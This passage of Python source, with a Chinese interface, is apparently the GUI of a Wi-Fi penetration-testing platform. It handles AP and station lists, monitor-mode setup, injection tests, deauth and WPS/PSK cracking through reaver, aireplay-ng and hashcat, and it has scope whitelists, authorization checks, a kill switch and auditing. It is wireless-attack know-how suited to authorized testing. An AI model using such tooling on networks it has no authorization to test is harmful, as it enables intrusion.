                    try:
                        self.ap_list.selection_set(idx)
                        self.dash_ap_list.selection_set(idx)
                    finally:
                        self._syncing_ap_selection = False
                    break

    @staticmethod
    def _sync_listbox(box, texts) -> None:
        """Reconcile a Listbox to texts in place, no wholesale rebuild."""
        current = list(box.get(0, "end"))
        if current == texts:
            return
        yview = box.yview()
        while len(current) > len(texts):
            box.delete(len(current) - 1)
            current.pop()
        for idx, text in enumerate(texts):
            if idx < len(current):
                if current[idx] != text:
                    box.delete(idx)
                    box.insert(idx, text)
            else:
                box.insert("end", text)
        box.yview_moveto(yview[0])

    def _copy_selected_ap(self, event=None) -> str:
        # ap-list-stable-v1: Ctrl+C / right-click copies the full
        # AP line (full BSSID); Listbox text itself is not selectable.
        order = getattr(self, "_ap_display_order", None) or []
        ap = None
        if event is not None and getattr(event, "num", None) == 3:
            idx = event.widget.nearest(event.y)
            if 0 <= idx < len(order):
                ap = order[idx]
                self._syncing_ap_selection = True
                try:
                    self.ap_list.selection_clear(0, "end")
                    self.ap_list.selection_set(idx)
                    self.dash_ap_list.selection_clear(0, "end")
                    self.dash_ap_list.selection_set(idx)
                finally:
                    self._syncing_ap_selection = False
        if ap is None:
            ap = self._selected_ap()
        if not ap:
            return "break"
        line = (f"{ap['ssid']} {ap['bssid']} "
                f"CH{ap['channel']} {ap['power']}dBm")
        self.root.clipboard_clear()
        self.root.clipboard_append(line)
        self.log(f"已复制 AP：{line}")
        return "break"

    def _on_dev_sort(self, col: str) -> None:
        key = {"信号dBm": "signal", "数据包数": "packets", "MAC": "mac"}.get(col)
        if not key:
            return
        reverse = not self._dev_sort[1] if self._dev_sort[0] == key else False
        self._dev_sort = (key, reverse)
        self.stations = sort_devices(self.stations, key, reverse=reverse)
        sel = self._selected_ap()
        self._show_devices(sel["bssid"] if sel else "")

    def _selected_ap(self) -> dict | None:
        sel = self.ap_list.curselection()
        if not sel:
            return None
        # The listboxes show the sorted display order, not self.aps.
        order = getattr(self, "_ap_display_order", None) or self.aps
        return order[sel[0]] if sel[0] < len(order) else None

    def _on_dev_select(self, _event=None) -> None:
        pass  # selection is read on demand by _deauth_selected_station

    def _selected_station(self) -> dict | None:
        sel = self.dev_tree.selection()
        if not sel:
            return None
        vals = self.dev_tree.item(sel[0], "values")
        if not vals:
            return None
        for st in self.stations:
            if st["mac"] == vals[0]:
                return st
        return {"mac": vals[0], "bssid": vals[4]}

    def _show_devices(self, bssid: str) -> None:
        # v0.4.16 fix (Kali 2026-11-30): same wipe as the AP list —
        # rebuilding the device tree on every scan update cleared the
        # user's device selection too. Preserve the selected MAC.
        sel_station = self._selected_station()
        sel_mac = sel_station["mac"] if sel_station else None
        for row in self.dev_tree.get_children():
            self.dev_tree.delete(row)
        restore = None
        for st in self.stations:
            if bssid and st["bssid"] != bssid:
                continue
            is_own = st["mac"] == nic.WLAN1_MAC
            in_scope = st["bssid"] in self.scope.bssids
            flag = "本机" if is_own else ("约定目标" if in_scope else "")
            online = "在线" if st["last_seen"] else "未知"
            iid = self.dev_tree.insert("", "end", values=(
                st["mac"], _oui(st["mac"]), "", st["power"],
                st["bssid"], st["first_seen"], st["last_seen"],
                st["packets"], online, flag))
            if sel_mac and st["mac"] == sel_mac:
                restore = iid
        if restore is not None:
            self.dev_tree.selection_set(restore)

    def _on_ap_select(self, _event=None) -> None:
        # Same guard as _on_dash_ap_select: the mirror selection_set
        # below fires <<ListboxSelect>> on the other listbox.
        if getattr(self, "_syncing_ap_selection", False):
            return
        ap = self._selected_ap()
        if ap:
            sel = self.ap_list.curselection()
            if sel:
                self._syncing_ap_selection = True
                try:
                    self.dash_ap_list.selection_clear(0, "end")
                    self.dash_ap_list.selection_set(sel[0])
                finally:
                    self._syncing_ap_selection = False
            self._show_devices(ap["bssid"])

    def _refresh_tasks(self) -> None:
        for row in self.task_tree.get_children():
            self.task_tree.delete(row)
        stats = self.store.stats()
        for key, val in (("已发现", stats["found"]), ("攻击中", stats["attacking"]),
                         ("已破解", stats["cracked"])):
            self.stat_lbls[key].config(text=str(val))
        self.stat_lbls["成功率"].config(text=f"{stats['success_rate']:.0f}%")
        # Success-rate bar under the 成功率 card (counselor style).
        if self.success_bar is not None and self.success_bar_fill is not None:
            try:
                w = self.success_bar.winfo_width() or 200
                self.success_bar.coords(
                    self.success_bar_fill, 0, 0,
                    max(0, int(w * stats["success_rate"] / 100.0)), 8)
            except tk.TclError:
                pass
        self._refresh_recent_and_today()
        self._refresh_distribution()
        for t in self.store.list_tasks():
            progress = t.get("progress") or 0
            self.task_tree.insert("", "end", values=(
                t["id"], t["ssid"], t["bssid"], t["channel"], t["state"],
                t["method"], f"{progress:.0f}%",
                _fmt_elapsed(self.store.elapsed_s(t["id"])),
                t["next_step"] or t["result"] or ""))

    def _preflight_items(self) -> list:
        """Honest pre-flight: (name, good|None, detail).

        good=None means '演示（未实测）' — never a fake ✓.
        """
        if self.demo:
            return [
                (f"{self._monitor_iface}", None, "演示（未实测）"),
                ("sage.policy.txt 存在", None, "演示（未实测）"),
                ("hashcat 可用", None, "演示（未实测）"),
                ("本地 AI 已连接", None, "演示（未实测）"),
                ("范围白名单已加载", len(self.scope.entries) > 0, f"{len(self.scope.entries)} 条"),
                ("授权校验（有效期+哈希）", self.scope.authorization_ok(), self.scope.auth_reason),
                ("Kill Switch 状态", not self.killswitch.is_locked(),
                 "已锁定：需解除锁定" if self.killswitch.is_locked() else "未锁定"),
            ]
        # v0.4.2: monitor interfaces report `state UNKNOWN` in ip link
        # (no carrier) while UP and capturing — state == "UP" refused a
        # working wlan1mon. nic.wlan1mon_ready() checks type monitor +
        # the UP flag instead. v0.4.11: the monitor interface is the
        # detected one (default wlan1mon).
        wlan1mon, wlan1mon_reason = nic.wlan1mon_ready(self._monitor_iface)
        sage_path = os.path.expanduser("~/sage.policy.txt")
        sage_ok = os.path.exists(sage_path) and os.path.getsize(sage_path) > 0
        pmkid_ok, _ = pmkid_tools_present()
        ok, via = ai_bridge.check_ai_available()
        return [
            (f"{self._monitor_iface}", wlan1mon, wlan1mon_reason),
            ("sage.policy.txt 存在", sage_ok, sage_path),
            ("hashcat 可用", bool(shutil.which("hashcat")), "which hashcat"),
            ("本地 AI 已连接", ok, via),
            ("PMKID 工具", pmkid_ok, "hcxdumptool + hcxpcapngtool（缺失则 PMKID 按钮禁用）"),
            ("reaver", bool(shutil.which("reaver")), "WPS 链"),
            ("aireplay-ng", bool(shutil.which("aireplay-ng")), "注入测试/deauth"),
            ("airodump-ng", bool(shutil.which("airodump-ng")), "扫描/抓包"),
            ("bully（可选）", bool(shutil.which("bully")), "第二 WPS 引擎，缺失跳过"),
            ("范围白名单已加载", len(self.scope.entries) > 0, f"{len(self.scope.entries)} 条"),
            ("授权校验（有效期+哈希）", self.scope.authorization_ok(), self.scope.auth_reason),
            ("Kill Switch 状态", not self.killswitch.is_locked(),
             "已锁定：需解除锁定" if self.killswitch.is_locked() else "未锁定"),
        ]

    def _refresh_preflight(self) -> None:
        """platform-complete-v1: compute off main thread."""
        def _work():
            try:
                parts = []
                for name, good, detail in self._preflight_items():
                    mark = "演示" if good is None else ("✓" if good else "✗")
                    parts.append(f"{mark} {name}（{detail}）")
                self._ui_queue.put(
                    ("preflight", "自检： " + "  ".join(parts)))
            except Exception as exc:
                self._ui_queue.put(("log", f"自检刷新异常：{exc!r}"))
        threading.Thread(target=_work, daemon=True,
                         name="preflight").start()

    def _build_nic_rows(self) -> None:
        """(Re)build the NIC panel rows from detected interfaces.

        The channel button is enabled only for monitor-mode rows
        (v0.4.11 — any monitor interface, not only wlan1mon); eth0
        rows are visibly grey and disabled. Rows are rebuilt when
        the interface set changes (e.g. wlan1mon created/deleted).
        """
        for frame in self._nic_rows.values():
            frame.destroy()
        self._nic_rows = {}
        self._nic_labels = {}
        self._nic_detail_labels = {}
        for row in nic.interface_status():
            iface = row["name"]
            frame = tk.Frame(self._nic_frame, bg=BG)
            frame.pack(side="left", padx=6)
            self._nic_rows[iface] = frame
            note = "（仅显示，不可用）" if iface == "eth0" else ""
            lbl = tk.Label(frame, text=f"{iface}{note}: ?", bg=BG, fg=FG,
                           font=("Monospace", 9))
            lbl.pack(anchor="w")
            self._nic_labels[iface] = lbl
            detail = tk.Label(frame, text="", bg=BG, fg=MUTED,
                              font=("Monospace", 8))
            detail.pack(anchor="w")
            self._nic_detail_labels[iface] = detail
            btns = tk.Frame(frame, bg=BG)
            btns.pack(anchor="w")
            is_monitor = row.get("mode") == "monitor"
            for action, text in (("switch", "切换"), ("channel", "换信道"),
                                 ("stop", "停止"), ("start", "启动")):
                state = "disabled" if iface == "eth0" else "normal"
                if action == "channel" and not is_monitor:
                    state = "disabled"
                if state == "disabled":
                    # Visibly grey, not just state="disabled": grey bg/fg.
                    tk.Button(btns, text=text, bg=DISABLED_BG, fg=DISABLED_FG,
                              disabledforeground=DISABLED_FG,
                              activebackground=DISABLED_BG,
                              font=("Monospace", 9), state="disabled",
                              command=lambda i=iface, a=action: self._on_nic_action(i, a)
                              ).pack(side="left", padx=1)
                else:
                    tk.Button(btns, text=text, bg=CARD, fg=FG,
                              font=("Monospace", 9),
                              command=lambda i=iface, a=action: self._on_nic_action(i, a)
                              ).pack(side="left", padx=1)

    def _refresh_nic(self) -> None:
        """platform-complete-v1: detect off main thread."""
        def _work():
            try:
                self._ui_queue.put(("nic_rows", nic.interface_status()))
            except Exception as exc:
                self._ui_queue.put(("log", f"网卡刷新异常：{exc!r}"))
        threading.Thread(target=_work, daemon=True,
                         name="nic-refresh").start()

    def _apply_nic_rows(self, rows) -> None:
        if {r["name"] for r in rows} != set(self._nic_rows):
            self._build_nic_rows()
        for row in rows:
            lbl = self._nic_labels.get(row["name"])
            if lbl:
                lbl.config(text=f"{row['name']}: {row['mode'] or '?'} "
                                f"CH{row['channel'] or '?'} {row['state'] or '?'}")
            detail = self._nic_detail_labels.get(row["name"])
            if detail is not None:
                mon = row.get("monitor")
                mon_txt = "监听✓" if mon is True else ("监听✗" if mon is False else "监听?")
                inj = (row.get("injection") or "未测")
                if len(inj) > 24:
                    inj = inj[:24] + "…"
                detail.config(text=f"{row.get('driver') or '驱动?'} · "
                                   f"{row.get('chipset') or '芯片?'} · "
                                   f"{row.get('role') or ''} · {mon_txt} · 注入{inj}")

    def _draw_charts(self) -> None:
        c = self.chart
        c.delete("all")
        c.create_text(8, 10, anchor="w", text="信号 / 信道",
                      fill=FG, font=("Monospace", 10))
        x = 8
        for ap in self.aps or []:
            try:
                power = abs(int(ap["power"]))
            except (ValueError, TypeError):
                power = 50
            h = max(6, 50 - power // 2)
            c.create_rectangle(x, 60 - h, x + 24, 60, fill=GREEN, outline=BORDER)
            c.create_text(x + 12, 66, text=f"CH{ap['channel']}", fill=FG,
                          font=("Monospace", 8))
            x += 36

    # -- logging / queue ------------------------------------------------------
    def log(self, line: str) -> None:
        # v0.4.10: both stores are capped. The list used to grow
        # without bound and the Text widget with it (see the module
        # constants above); the widget is trimmed in chunks so a
        # flood pays one delete per chunk, not one per line.
        line = redact_line(line)  # platform-complete-v1
        self._log_lines.append(line)
        if len(self._log_lines) > LOG_MAX_LINES:
            del self._log_lines[:len(self._log_lines) - LOG_MAX_LINES]
        try:
            self.log_text.insert("end", line + "\n")
            self._log_widget_lines += line.count("\n") + 1
            if self._log_widget_lines > LOG_MAX_LINES + LOG_TRIM_CHUNK:
                excess = self._log_widget_lines - LOG_MAX_LINES
                self.log_text.delete("1.0", f"{excess + 1}.0")
                self._log_widget_lines -= excess
            self.log_text.see("end")
        except tk.TclError:
            pass

    def _transition_checked(self, tid, state, **kw) -> bool:
        """platform-complete-v1: transition + verify DB state.
        Already-in-state counts as success; anything else logs."""
        try:
            self.store.transition(tid, state, **kw)
        except Exception as exc:
            task = self.store.get_task(tid)
            if task and task.get("state") == state:
                return True
            self.log(f"任务 #{tid} 状态转换到 {state} 失败：{exc}")
            return False
        task = self.store.get_task(tid)
        return bool(task and task.get("state") == state)

    def restore_card(self, reason: str = "") -> bool:
        """platform-complete-v1: idempotent card hand-back.

        Physical card left in monitor mode -> managed; then
        nmcli managed yes. rc checked, never falsely reported.
        Safe from worker/main/atexit (lock + released flag).
        """
        if getattr(self, "demo", False):
            return True
        with self._restore_lock:
            attack = getattr(self, "_attack_iface", "wlan1")
            # nic-autoselect-v1: defence in depth — the attack
            # card is never a '<parent>mon' monitor interface;
            # nmcli does not know it (Kali 2026-12-18 hand-back
            # rc=10). Hand back the parent card instead.
            if attack.endswith("mon") and len(attack) > 3:
                attack = attack[:-3]
            ok = True
            try:
                mode = nic._live_mode(attack)
            except Exception:
                mode = ""
            cmds = []
            if mode == "monitor" and not nic.is_virtual_iface(attack):
                cmds += nic.restore_physical_commands(attack)
            # nic-no-saved-net-v1: 只在真交回时 managed yes。启动
            # 对账无条件 managed yes 会触发 NM 自动连保存网络，
            # 平台没点启动射频就被定在保存网络信道（CH11）。
            if mode == "monitor" or self._card_released:
                cmds.append(["nmcli", "dev", "set", attack,
                             "managed", "yes"])
                # nic-parent-down-v1: takeover left the parent
                # down so the monitor could change channel;
                # hand-back brings it up for NetworkManager.
                cmds.append(["ip", "link", "set", attack, "up"])
            for res in nic.run_commands(cmds, timeout=15):
                if res.get("rc") != 0:
                    ok = False
                    msg = (f"网卡 {attack} 交回失败"
                           f"（{reason}）：{' '.join(res['cmd'])} "
                           f"rc={res.get('rc')} {res.get('out','')[:100]}")
                    if threading.current_thread() is threading.main_thread():
                        self.log(msg)
                    else:
                        self._ui_queue.put(("log", msg))
            if ok and self._card_released:
                msg = f"网卡 {attack} 已交回 NetworkManager 管理（{reason}）。"
                if threading.current_thread() is threading.main_thread():
                    self.log(msg)
                else:
                    self._ui_queue.put(("log", msg))
            # 交回失败保留标志，下次 restore 还会重试 managed yes，
            # 不假装已交回。
            if ok:
                self._card_released = False
            return ok

    def _drain_queue(self) -> None:
        """platform-complete-v1: bounded log drain; progress
        throttled/merged; task_done idempotent and audited from
        the DB's actual state, not the requested one."""
        log_done = 0
        dropped = 0
        while True:
            try:
                kind, payload = self._ui_queue.get_nowait()
            except queue.Empty:
                break
            try:
                if kind == "log":
                    if log_done >= LOG_MAX_PER_TICK:
                        dropped += 1
                        continue
                    log_done += 1
                    self.log(payload)
                elif kind == "progress":
                    tid, parsed = payload
                    progress = None
                    speed = ""
                    if isinstance(parsed.get("progress"), (int, float)):
                        progress = float(parsed["progress"])
                    elif isinstance(parsed.get("progress"), (tuple, list)):
                        progress = float(parsed["progress"][2])
                    if parsed.get("speed"):
                        speed = str(parsed["speed"])
                    now = time.monotonic()
                    last = self._progress_last.get(tid, 0)
                    if progress is not None and progress < 100 \
                            and now - last < 1.0:
                        continue
                    self._progress_last[tid] = now
                    self.store.update_progress(
                        tid, progress=progress, speed=speed)
                    self._refresh_tasks()
                elif kind == "task_field":
                    tid, fields = payload
                    self.store.update_progress(tid, **fields)
                elif kind == "psk":
                    tid, psk = payload
                    self._cracked_psk[tid] = psk
                elif kind == "scan":
                    gen, aps, stations = payload
                    if gen != self._scan_generation:
                        continue
                    self.aps, self.stations = aps, stations
                    self._aps_updated_at = time.monotonic()
                    self._refresh_ap_list()
                    ap = self._selected_ap()
                    self._show_devices(ap["bssid"] if ap else "")
                    self._draw_charts()
                    self._refresh_tasks()
                elif kind == "web_result":
                    wname, wresult = payload
                    self._web_show_result(wname, wresult)
                elif kind == "preflight":
                    self.preflight_lbl.config(text=payload)
                elif kind == "nic_rows":
                    self._apply_nic_rows(payload)
                elif kind == "defense_result":
                    self._defense_lbl.config(text=payload)
                elif kind == "refresh_nic":
                    self._refresh_nic()
                    self._refresh_preflight()
                elif kind == "task_done":
                    if isinstance(payload, dict):
                        tid = payload["tid"]
                        state = payload["status"]
                        note = payload["note"]
                    else:
                        tid, state, note = payload
                    if tid in self._done_reported:
                        continue
                    self._done_reported.add(tid)
                    self._transition_checked(tid, state, note=note)
                    task = self.store.get_task(tid)
                    actual = task.get("state") if task else state
                    if task is not None and actual != state:
                        self.log(f"任务 #{tid} 实际状态 {actual}，"
                                 f"与上报 {state} 不符，按实际记录。")
                    if task is not None:
                        if not self._audit_event(
                                "执行",
                                action=f"任务 #{tid} {task['method']} {actual}",
                                target=f"{task['ssid']} {task['bssid']}",
                                detail_ref=redact_line(note),
                                result=actual):
                            self._audit_fail_closed("任务完成审计写入")
                        self._write_evidence_pack(task, actual, note)
                    self._refresh_tasks()
                    self._refresh_queue()
                    if not self.store.attacking_tasks() \
                            and self.parallel.active_count() == 0:
                        self.restore_card(reason="任务结束")
            except Exception as exc:
                self.log(f"队列处理异常（{kind}）：{exc!r}")
        if dropped:
            self.log(f"[日志限流：本轮丢弃 {dropped} 行子进程输出，"
                     f"只保留前 {LOG_MAX_PER_TICK} 行]")

    # -- Topmost modal dialogs (v0.4.11 audit fix) -----------------------
    # Tk's stock simpledialog/messagebox dialogs can slip behind the
    # main window on GNOME (Kali 2026-11-24 13:22: the WPS -p PIN
    # dialog vanished without OK and the whole GUI went unclickable
    # while the clock kept ticking — the hidden dialog still held
    # the modal grab). Every modal dialog in this GUI goes through
    # these helpers, which pin the dialog on top of the main window
    # (transient + -topmost + grab + focus) so it can never hide
    # behind it and wedge the GUI.
    def _modal_dialog(self, title, message, entry=False, show=None,
                      confirm=False, integer=False, minvalue=None,
                      maxvalue=None):
        """One modal dialog, pinned on top. Returns the typed string
        (entry), an int (integer), True/False (confirm), or True on
        OK (alert); None on cancel/close for entry and integer."""
        win = tk.Toplevel(self.root)
        win.title(title)
        win.transient(self.root)
        win.attributes("-topmost", True)
        win.resizable(False, False)
        tk.Label(win, text=message, bg=CARD, fg=FG, justify="left",
                 wraplength=420).pack(padx=14, pady=(12, 8))
        var = tk.StringVar(win)
        ent = None
        if entry or integer:
            ent = tk.Entry(win, textvariable=var, show=show or "",
                           width=40, bg=CARD, fg=FG,
                           insertbackground=FG)
            ent.pack(padx=14, pady=(0, 8))
        err = tk.Label(win, text="", bg=CARD, fg="#ff5555")
        err.pack(padx=14)
        result = {"value": None}

        def _ok(_evt=None):
            if integer:
                try:
                    value = int(var.get().strip())
                except ValueError:
                    err.config(text="请输入一个整数。")
                    return
                if minvalue is not None and value < minvalue:
                    err.config(text=f"不能小于 {minvalue}。")
                    return
                if maxvalue is not None and value > maxvalue:
                    err.config(text=f"不能大于 {maxvalue}。")
                    return
                result["value"] = value
            elif entry:
                result["value"] = var.get()
            else:
                result["value"] = True
            win.destroy()

        def _cancel(_evt=None):
            result["value"] = False if confirm else None
            win.destroy()

        btns = tk.Frame(win, bg=CARD)
        btns.pack(padx=14, pady=(0, 12))
        tk.Button(btns, text="OK", width=10, bg=CARD, fg=FG,
                  font=("Monospace", 9), command=_ok).pack(side="left", padx=4)
        if entry or integer or confirm:
            tk.Button(btns, text="Cancel", width=10, bg=CARD, fg=FG,
                      font=("Monospace", 9), command=_cancel).pack(
                          side="left", padx=4)
        win.bind("<Return>", _ok)
        win.bind("<Escape>", _cancel)
        win.protocol("WM_DELETE_WINDOW", _cancel)
        # modal-grabfix-v1: grab only once the dialog is mapped.
        # Kali 2026-12-18: grab_set() before the window was
        # viewable raised "grab failed: window not viewable",
        # which aborted the monitor-rebuild alert and was logged
        # as a rebuild failure. Retry from the event loop; a
        # dialog that never maps stays usable without the grab
        # instead of raising into the caller.
        def _grab_when_viewable():
            try:
                if not win.winfo_exists():
                    return
                if win.winfo_viewable():
                    win.grab_set()
                else:
                    win.after(50, _grab_when_viewable)
            except tk.TclError:
                pass
        win.update_idletasks()
        win.after(10, _grab_when_viewable)
        win.lift()
        # Re-assert -topmost once the window exists (some WMs only
        # honour the hint on map; harmless to set twice).
        win.update_idletasks()
        win.attributes("-topmost", True)
        if ent is not None:
            ent.focus_set()
        else:
            win.focus_set()
        win.wait_window()
        return result["value"]

    def _alert(self, title, message):
        self._modal_dialog(title, message)

    def _confirm(self, title, message):
        return bool(self._modal_dialog(title, message, confirm=True))

    def _ask_text(self, title, prompt, show=None):
        return self._modal_dialog(title, prompt, entry=True, show=show)

    def _ask_int(self, title, prompt, minvalue=None, maxvalue=None):
        return self._modal_dialog(title, prompt, integer=True,
                                  minvalue=minvalue, maxvalue=maxvalue)

    # -- NIC actions (P0) -----------------------------------------------------
    # nic-oneclick-v1: 攻击卡「启动」一键重建监听口 + 刷新自检，
    # 不用再单独点「重建监听口」。
    # nic-no-saved-net-v1: 启动不再连接保存的网络。旧版先跑
    # nmcli device connect 把射频定在保存网络的信道上（本机
    # asus3000 CH11），换机器没保存网络就失败、保存网络不在
    # 目标信道就定错信道。启动只建监听口，信道由选中目标
    # 决定（_rebuild_monitor），链条换信道时断开关联释放射频。
    def _auto_takeover_radio(self) -> None:
        """nic-no-saved-net-v1: platform start takes the attack
        card by default — disconnect saved network, managed-no,
        build monitor. No manual 启动 click needed."""
        if self.demo:
            return
        self.log(f"平台启动自动接管攻击卡 {self._attack_iface}，不用点启动。")
        self._start_wlan1_oneclick(self._attack_iface)

    def _start_wlan1_oneclick(self, iface: str) -> None:
        if self._scan_proc is not None or getattr(self, "_scan_starting", False):
            self.log("一键启动被拒：实时扫描正在运行，先点「停止实时扫描」再启动网卡。")
            self._alert("扫描正在运行", "先点「停止实时扫描」，再点网卡「启动」。")
            return
        self.log(f"一键启动：{iface} 只建监听口，不连接保存的网络。")
        # nic-no-saved-net-v1: 系统开机可能已自动连上保存网络把
        # 射频定在它的信道上（本机 asus3000 CH11，平台没连也
        # 显示 CH11）。启动先断开攻击卡并交出 NM 管理释放射频：
        # 只断开不 managed-no，NM 会自动重连保存网络再次定住。
        # 监听口已就绪跳过重建时也一样。未关联时断开 rc 非 0
        # 正常，日志明说、不拦重建；managed-no 成功才算接管。
        for res in nic.run_commands(
                [["nmcli", "device", "disconnect", iface]]
                + nic.disconnect_commands(iface)
                + [["nmcli", "dev", "set", iface, "managed", "no"]],
                timeout=10):
            self.log(f"一键启动：断开 {iface} 释放射频："
                     f"{' '.join(res['cmd'])} → rc={res['rc']}")
            if res['cmd'][-2:] == ["managed", "no"] and res.get("rc") == 0:
                self._card_released = True
        # nic-fresh-monitor-v1: always delete + recreate the
        # monitor interface on takeover, even when it reports
        # ready. Reusing the previous session's wlan1mon left
        # the radio stuck on CH1 (Kali 2026-12-19, reproduced
        # across a platform restart); a fresh interface hops
        # all channels. A live scan is already refused above,
        # so nothing is deleted under a running airodump.
        if self._scan_proc is not None or getattr(self, "_scan_starting", False):
            self.log("一键启动：实时扫描正在运行，不重建监听口，扫描保持不变。")
        else:
            self.log(f"一键启动：删旧建新监听口 {self._monitor_iface}（不复用旧状态）。")
            try:
                # nic-oneclick-v1: reuse the 重建监听口 handler
                # itself — same commands, logging, alert and
                # refresh as clicking that button.
                self._rebuild_monitor()
            except Exception as exc:  # noqa: BLE001
                self.log(f"一键启动：重建监听口失败：{exc}")
        # Refresh rows + self-check so ✗/✓ reflects the
        # result of this click (rebuild already refreshed; doing
        # it again is idempotent and covers the skip/failure
        # paths, where the self-check must stay ✗).
        self._refresh_nic()
        self._refresh_preflight()

    def _on_nic_action(self, iface: str, action: str) -> None:
        if action != "stop" and self._radio_busy_refuse("网卡操作"):
            return
        if iface == "eth0" or not nic.is_wireless(iface):
            self.log("eth0 仅显示状态，不可停/不可切。")
            return
        if self.demo:
            self.log(f"演示模式：网卡操作 {iface} {action} 未执行（样例）。")
            return
        # nic-no-saved-net-v1: 攻击卡由自动选择决定，不写死 wlan1。
        if action == "start" and iface == self._attack_iface:
            self._start_wlan1_oneclick(iface)
            return
        if action == "stop":
            # Stop tasks using the interface first, then the interface.
            self.on_stop()
            cmds = nic.stop_interface_commands(iface)
        elif action == "start":
            cmds = nic.start_interface_commands(
                iface, parent=self._attack_iface)
        elif action == "switch":
            if iface == self._monitor_iface:
                ready, _ = nic.wlan1mon_ready(self._monitor_iface)
                cmds = (nic.stop_interface_commands(iface) if ready
                        else nic.start_interface_commands(
                            iface, parent=self._attack_iface))
            else:
                rows = {r["name"]: r for r in nic.interface_status()}
                state = rows.get(iface, {}).get("state", "")
                cmds = (nic.stop_interface_commands(iface) if state == "UP"
                        else nic.start_interface_commands(
                            iface, parent=self._attack_iface))
        elif action == "channel":
            # v0.4.11: any monitor-mode interface, not only wlan1mon.
            rows = {r["name"]: r for r in nic.interface_status()}
            if rows.get(iface, {}).get("mode") != "monitor":
                self.log(f"换信道只允许对监听口（{iface} 不是 monitor）。")
                return
            ch = self._ask_int("换信道", f"{iface} 目标信道（1-14 / 36 / 44 / 149）：",
                                         minvalue=1, maxvalue=200)
            if ch is None:
                return
            ok, reason = nic.switch_channel(ch, iface, self._attack_iface)
            self.log(f"换信道 {iface} → {ch}：{'PASS' if ok else 'FAIL'}（{reason}）")
            self._refresh_nic()
            return
        else:
            return
        for res in nic.run_commands(cmds):
            self.log(f"网卡 {iface} {action}：{' '.join(res['cmd'])} → rc={res['rc']} {res['out'][:120]}")
        if iface == self._monitor_iface and action in ("start", "switch"):
            # The v2 script needs root (iw/ip); the GUI runs as a normal
            # user, so its start fails rc=255 'Operation not permitted'.
            # Say so plainly instead of leaving the cryptic rc behind.
            ready, reason = nic.wlan1mon_ready(self._monitor_iface)
            if not ready:
                self.log(f"网卡 {iface} 启动未成功（{reason}）："
                         "平台需以 root 运行，确认后重点「启动」。")
        self._refresh_nic()
        self._refresh_preflight()

    # -- attack start (P0) ------------------------------------------------------
    # attack-radio-prep-v1: 攻击开始前先独占网卡。2026-12-12 真机
    # 任务 #22：实时扫描全信道跳频和 reaver 定信道抢同一张卡，
    # 关联一直超时；一键停止删掉 wlan1mon 后任务 #23 直接
    # No such device。修法：停扫描、确认监听口在，不在就自动
    # 重建，重建还不行就不建任务、不盲跑。
    def _prepare_radio_for_attack(self, method_name: str) -> bool:
        if self.demo:
            return True
        if self._scan_proc is not None or getattr(self, "_scan_starting", False):
            self.log(f"攻击开始前自动停止实时扫描（{method_name} 要独占"
                     f"{self._monitor_iface} 定信道，扫描跳频会抢卡）。")
            self._stop_scan_procs()
            self.log("实时扫描已停，网卡交给攻击任务（未触发 Kill Switch）。")
        # nic-fresh-monitor-v1: attack start also deletes +
        # recreates the monitor interface; a reused one can
        # report ready with the radio on the wrong channel.
        # Scan is already stopped above, so the rebuild
        # handler's scan-running refusal cannot trigger here;
        # a refusal or failed rebuild aborts the attack.
        if self._rebuild_monitor():
            self.log(f"监听口 {self._monitor_iface} 已删旧建新就绪。")
            return True
        self.log("攻击未启动：监听口重建未成功，不用旧状态盲跑。")
        return False

    def _release_card_from_nm(self, q=None, cancel=None) -> bool:
        """platform-complete-v1: managed-no AFTER channel switch
        (disconnect needs NM or iw first), rc checked."""
        if cancel is not None and cancel.is_set():
            return False
        attack_iface = getattr(self, "_attack_iface", "wlan1")
        ok = True
        for res in nic.run_commands(
                [["nmcli", "dev", "set", attack_iface,
                  "managed", "no"]], timeout=15):
            if res.get("rc") != 0:
                ok = False
            msg = (f"网卡 {attack_iface} 交出 NetworkManager 管理"
                   f"→ rc={res.get('rc')}")
            if q is not None:
                q.put(("log", msg))
            else:
                self.log(msg)
        if ok:
            self._card_released = True
        return ok

    def _ensure_radio_worker(self, q, channel) -> bool:
        """Step-to-step radio verification from a worker
        (no Tk): delete + recreate the monitor interface,
        then set the target channel."""
        # nic-fresh-monitor-v1: never trust a reused monitor
        # interface before an attack either — it can report
        # ready with the radio stuck on the wrong channel.
        q.put(("log", "射频复查：删旧建新监听口…"))
        cmds = nic.start_interface_commands(
            self._monitor_iface, parent=self._attack_iface,
            channel=int(channel) if str(channel).isdigit() else 6)
        for res in nic.run_commands(cmds, timeout=20):
            q.put(("log", f"重建监听口：{' '.join(res['cmd'])} "
                          f"→ rc={res.get('rc')}"))
        ready, reason = nic.wlan1mon_ready(self._monitor_iface)
        if not ready:
            q.put(("log", f"射频复查失败：{reason}"))
            return False
        ch = int(channel) if str(channel).isdigit() else 6
        # nic-fresh-monitor-v1: no bounce (its switch_channel
        # success check is a false positive on this driver);
        # fresh interface + one direct set to the target.
        ok, why = nic.switch_channel(ch, self._monitor_iface,
                                     self._attack_iface)
        q.put(("log", f"射频复查换信道 {ch}：{'PASS' if ok else 'FAIL'}（{why}）"))
        return ok

    def _injection_gate(self, tid, q, ap, cancel) -> bool:
        """platform-complete-v1: registered, directed, fail-closed."""
        if not shutil.which("aireplay-ng"):
            q.put(("log", "注入测试失败：未装 aireplay-ng（fail-closed）。"))
            return False
        lines = []
        side = ChainRunner(
            log_cb=lambda line: (lines.append(line),
                                 _put_log_bounded(q, line)),
            cancel=cancel)
        self.parallel.attach(tid, side)
        try:
            res = side.run(
                injection_test_command(self._monitor_iface,
                                       bssid=ap.get("bssid", "")),
                timeout_s=40)
        finally:
            self.parallel.detach(tid, side)
        if res.get("stopped") or cancel.is_set():
            q.put(("log", "注入测试被取消。"))
            return False
        if res.get("timed_out"):
            q.put(("log", "注入测试超时（fail-closed，未跑攻击链）。"))
            return False
        ok, reason = parse_injection_output("\n".join(lines))
        q.put(("log", f"注入测试：{reason}"))
        return ok

    def _wps_outcome(self, tid, q, parsed, res, label):
        """platform-complete-v1: shared WPS verdict; PIN-only is
        not cracked; locked/assoc/rate distinguished."""
        if parsed.get("psk"):
            q.put(("psk", (tid, parsed["psk"])))
            q.put(("task_field", (tid, {"progress": 100.0,
                                        "wps_status": f"{label}已破解"})))
            return _outcome("已破解", f"{label}已破解：PSK 仅任务详情可见",
                            "cracked", tid=tid)
        if res.get("watchdog"):
            return _outcome("失败", f"{label}看门狗退出：{res['watchdog']}",
                            "assoc_fail", tid=tid)
        if res.get("stopped"):
            return _outcome("失败", f"{label}被取消", "cancelled", tid=tid)
        if parsed.get("pin"):
            return _outcome("失败", f"{label}只得到 PIN，未取得 PSK",
